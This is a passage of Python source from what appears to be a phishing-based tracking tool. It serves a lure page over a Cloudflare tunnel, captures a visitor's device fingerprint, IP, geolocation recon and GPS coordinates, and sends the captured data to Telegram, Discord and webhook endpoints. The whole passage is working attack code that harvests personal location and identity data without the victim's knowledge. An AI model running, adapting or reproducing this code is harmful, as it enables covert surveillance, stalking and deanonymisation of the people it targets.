    dev_brand, dev_model, brw_name, brw_ver = parse_ua(var_ua)

    info_json['device_brand']    = dev_brand
    info_json['device_model']    = dev_model
    info_json['browser']         = brw_name
    info_json['browser_version'] = brw_ver

    var_os       = info_json.get('os',          'N/A')
    var_platform = info_json.get('platform',    'N/A')
    var_cores    = info_json.get('cores',       'N/A')
    var_ram      = info_json.get('ram',         'N/A')
    var_vendor   = info_json.get('vendor',      'N/A')
    var_render   = info_json.get('render',      'N/A')
    var_res      = str(info_json.get('wd','?')) + 'x' + str(info_json.get('ht','?'))
    var_scr_avail= info_json.get('screen_avail','N/A')
    var_ip       = info_json.get('ip',          'N/A')
    var_local_ip = info_json.get('local_ip',    'N/A')
    var_lang     = info_json.get('language',    'N/A')
    var_langs    = info_json.get('languages',   'N/A')
    var_acc_lang = info_json.get('accept_lang', 'N/A')
    var_sec_ch   = info_json.get('sec_ch_ua',   'N/A')
    var_dnt      = info_json.get('dnt',         'N/A')
    var_cookies  = info_json.get('cookies',     'N/A')
    var_colorDep = info_json.get('color_depth', 'N/A')
    var_orient   = info_json.get('orientation', 'N/A')
    var_pxRatio  = info_json.get('pixel_ratio', 'N/A')
    var_maxTouch = info_json.get('max_touch',   'N/A')
    var_touchEv  = info_json.get('touch_event', 'N/A')
    var_tzName   = info_json.get('tz_name',     'N/A')
    var_tzOffset = info_json.get('tz_offset',   'N/A')
    var_conn     = info_json.get('conn_type',   'N/A')
    var_downlink = info_json.get('downlink',    'N/A')
    var_rtt      = info_json.get('rtt',         'N/A')
    var_bat_lvl  = info_json.get('bat_level',   'N/A')
    var_bat_chg  = info_json.get('bat_charging','N/A')
    var_canvas   = info_json.get('canvas_fp',   'N/A')
    var_audio    = info_json.get('audio_fp',    'N/A')
    var_devtools = info_json.get('dev_tools',   'N/A')
    var_gamut    = info_json.get('color_gamut', 'N/A')
    var_hdr      = info_json.get('hdr',         'N/A')
    var_dark     = info_json.get('dark_mode',   'N/A')
    var_pdf      = info_json.get('pdf_viewer',  'N/A')
    var_referer  = info_json.get('referer',     'N/A')
    var_cf_cc    = info_json.get('cf_country',  'N/A')

    data_row.extend([
        session_id, capture_time,
        var_os, var_platform, dev_brand, dev_model,
        var_cores, var_ram,
        var_vendor, var_render, var_res, var_scr_avail,
        brw_name, brw_ver, var_ua,
        var_lang, var_langs, var_acc_lang, var_sec_ch,
        var_dnt, var_cookies,
        var_colorDep, var_orient, var_pxRatio,
        var_maxTouch, var_touchEv,
        var_tzName, var_tzOffset,
        var_conn, var_downlink, var_rtt,
        var_bat_lvl, var_bat_chg,
        var_canvas, var_audio,
        var_devtools, var_gamut, var_hdr, var_dark, var_pdf,
        var_ip, var_local_ip, var_cf_cc, var_referer,
    ])

    # Print device block
    dt_flag = f'{R}⚠ DETECTED{W}' if var_devtools == 'Detected' else f'{G}Clean{W}'
    device_info = f"""
{Y}╔══════════════════════════════════════╗
  DEVICE FINGERPRINT — {session_id[:20]}
╚══════════════════════════════════════╝{W}

{G}[>] {C}Session ID    : {W}{session_id}
{G}[>] {C}Captured At   : {W}{capture_time}
{G}[+] {C}OS            : {W}{var_os}
{G}[+] {C}Platform      : {W}{var_platform}
{G}[+] {M}Device Brand  : {W}{dev_brand}
{G}[+] {M}Device Model  : {W}{dev_model}
{G}[+] {C}Browser       : {W}{brw_name} {brw_ver}
{G}[+] {C}CPU Cores     : {W}{var_cores}
{G}[+] {C}RAM           : {W}{var_ram} GB
{G}[+] {C}GPU           : {W}{var_render}
{G}[+] {C}Resolution    : {W}{var_res}  (avail: {var_scr_avail})
{G}[+] {C}Language      : {W}{var_lang}  ({var_acc_lang})
{G}[+] {C}Timezone      : {W}{var_tzName} ({var_tzOffset})
{G}[+] {C}Connection    : {W}{var_conn} | DL: {var_downlink} | RTT: {var_rtt}
{G}[+] {C}Battery       : {W}{var_bat_lvl} | Charging: {var_bat_chg}
{G}[+] {C}Touch Points  : {W}{var_maxTouch}
{G}[+] {C}Color Gamut   : {W}{var_gamut} | HDR: {var_hdr} | Dark: {var_dark}
{G}[+] {C}Canvas FP     : {W}{var_canvas}
{G}[+] {C}Audio FP      : {W}{var_audio}
{G}[+] {C}DevTools      : {W}{dt_flag}
{G}[+] {C}Local IP      : {W}{var_local_ip}
{G}[+] {C}Public IP     : {W}{var_ip}  (CF country: {var_cf_cc})
{G}[+] {C}Referer       : {W}{var_referer}
"""
    rprint(device_info)
    send_telegram(info_json, 'device_info')
    send_webhook(info_json,  'device_info')

    # IP recon
    ip_result = {}; raw_ip_data = {}
    var_continent = var_country = var_region = var_city = var_org = var_isp = 'N/A'
    try:
        if ip_address(var_ip).is_private:
            rprint(f'{Y}[!] Private IP — skipping recon{W}')
        else:
            ip_result, raw_ip_data = ip_recon(var_ip)
            if ip_result:
                var_continent = ip_result.get('continent','N/A')
                var_country   = ip_result.get('country',  'N/A')
                var_region    = ip_result.get('region',   'N/A')
                var_city      = ip_result.get('city',     'N/A')
                var_org       = ip_result.get('org',      'N/A')
                var_isp       = ip_result.get('isp',      'N/A')
                rprint(f'\n{Y}[!] IP Information :{W}\n')
                rprint(f'{G}[+] {C}Continent : {W}{var_continent}')
                rprint(f'{G}[+] {C}Country   : {W}{var_country}')
                rprint(f'{G}[+] {C}Region    : {W}{var_region}')
                rprint(f'{G}[+] {C}City      : {W}{var_city}')
                rprint(f'{G}[+] {C}Org       : {W}{var_org}')
                rprint(f'{G}[+] {C}ISP       : {W}{var_isp}\n')
                send_telegram(raw_ip_data, 'ip_info')
                send_webhook(raw_ip_data,  'ip_info')
            else:
                rprint(f'{R}[-] {C}All IP recon providers failed{W}')
    except ValueError:
        rprint(f'{Y}[!] Could not parse IP: {var_ip}{W}')

    data_row.extend([var_continent, var_country, var_region, var_city, var_org, var_isp])

    # Location
    gmaps_url   = None
    result_json = {}
    try:
        with open(result_path, 'r') as f:
            result_json = loads(f.read())
    except (OSError, decoder.JSONDecodeError) as e:
        rprint(f'{R}[-] {C}Result parse error ({session_id}): {str(e)}{W}')
        data_row.extend(['N/A'] * 7)
        csvout(data_row)
        clear(info_path, result_path)
        return

    status = result_json.get('status', '')
    has_gps = False
    var_lat = var_lon = var_acc = 'N/A'

    if status == 'success':
        has_gps  = True
        var_lat  = result_json.get('lat','N/A')
        var_lon  = result_json.get('lon','N/A')
        var_acc  = result_json.get('acc','N/A')
        var_alt  = result_json.get('alt','N/A')
        var_dir  = result_json.get('dir','N/A')
        var_spd  = result_json.get('spd','N/A')
        lat_c    = var_lat.replace(' deg','').strip()
        lon_c    = var_lon.replace(' deg','').strip()
        gmaps_url = f'https://www.google.com/maps/place/{lat_c}+{lon_c}'

        rprint(f'\n{Y}[!] Location Information :{W}\n')
        rprint(f'{G}[+] {C}Latitude   : {W}{var_lat}')
        rprint(f'{G}[+] {C}Longitude  : {W}{var_lon}')
        rprint(f'{G}[+] {C}Accuracy   : {W}{var_acc}')
        rprint(f'{G}[+] {C}Altitude   : {W}{var_alt}')
        rprint(f'{G}[+] {C}Direction  : {W}{var_dir}')
        rprint(f'{G}[+] {C}Speed      : {W}{var_spd}')
        rprint(f'{G}[+] {C}Google Maps: {W}{gmaps_url}\n')

        # Instant GPS notification — Telegram + Discord
        cap_dict = {
            'session_id': session_id,
            'timestamp' : capture_time,
            'device'    : f'{dev_brand} {dev_model}',
            'browser'   : f'{brw_name} {brw_ver}',
            'ip'        : var_ip,
            'country'   : var_country,
            'city'      : var_city,
            'lat'       : var_lat,
            'lon'       : var_lon,
            'acc'       : var_acc,
            'gmaps_url' : gmaps_url,
        }
        send_telegram_capture(cap_dict)
        send_discord_capture(cap_dict)

        # Legacy telegram/webhook handlers
        send_telegram(result_json,          'location')
        send_telegram({'url': gmaps_url},   'url')
        send_webhook(result_json,           'location')
        send_webhook({'url': gmaps_url},    'url')

        data_row.extend([var_lat, var_lon, var_acc, var_alt, var_dir, var_spd, gmaps_url])

        if kml_fname is not None:
            kmlout(var_lat, var_lon)
    else:
        var_err = result_json.get('error','Unknown / permission denied')
        rprint(f'{R}[-] {C}{var_err}\n')
        send_telegram(result_json, 'error')
        send_webhook(result_json,  'error')
        data_row.extend(['N/A','N/A','N/A','N/A','N/A','N/A','N/A'])

    # Update live table row
    with _live_table_lock:
        _live_table_rows.append({
            'session_id' : session_id,
            'timestamp'  : capture_time,
            'brand'      : dev_brand,
            'model'      : dev_model,
            'browser'    : brw_name,
            'brw_ver'    : brw_ver,
            'ip'         : var_ip,
            'country'    : var_country,
            'city'       : var_city,
            'has_gps'    : has_gps,
            'accuracy'   : var_acc,
            'dev_tools'  : var_devtools,
            'audio_fp'   : var_audio,
        })

    csvout(data_row)
    generate_report(session_id, info_json, result_json, ip_result, gmaps_url)
    clear(info_path, result_path)


# ───────────────────────────── output ───────────────────────────────

def kmlout(var_lat, var_lon):
    with open(TEMP_KML, 'r') as f:
        kml = f.read()
    kml = kml.replace('LONGITUDE', var_lon.strip(' deg'))
    kml = kml.replace('LATITUDE',  var_lat.strip(' deg'))
    out = f'{path_to_script}/{kml_fname}.kml'
    with open(out, 'w') as f:
        f.write(kml)
    rprint(f'{Y}[!] KML saved : {W}{out}')


def clear(info_path=INFO, result_path=RESULT):
    for p in [info_path, result_path]:
        try:
            with open(p, 'w+'):
                pass
        except OSError:
            pass


def cl_quit():
    global _watcher_active
    _watcher_active = False
    if _tunnel_proc:
        try:
            _tunnel_proc.terminate()
        except Exception:
            pass
    if path.isfile(PID_FILE):
        with open(PID_FILE, 'r') as f:
            pid = int(f.read().strip())
        kill(pid, SIGTERM)
        remove(PID_FILE)
    sys.exit()


# ─────────────────────────────── main ───────────────────────────────

try:
    banner()
    clear()
    SITE = template_select(SITE)
    server()
    if use_cloudflare:
        start_cloudflare_tunnel(int(port))
    wait()
except KeyboardInterrupt:
    rprint(f'\n{R}[-] {C}Keyboard Interrupt.{W}')
    cl_quit()
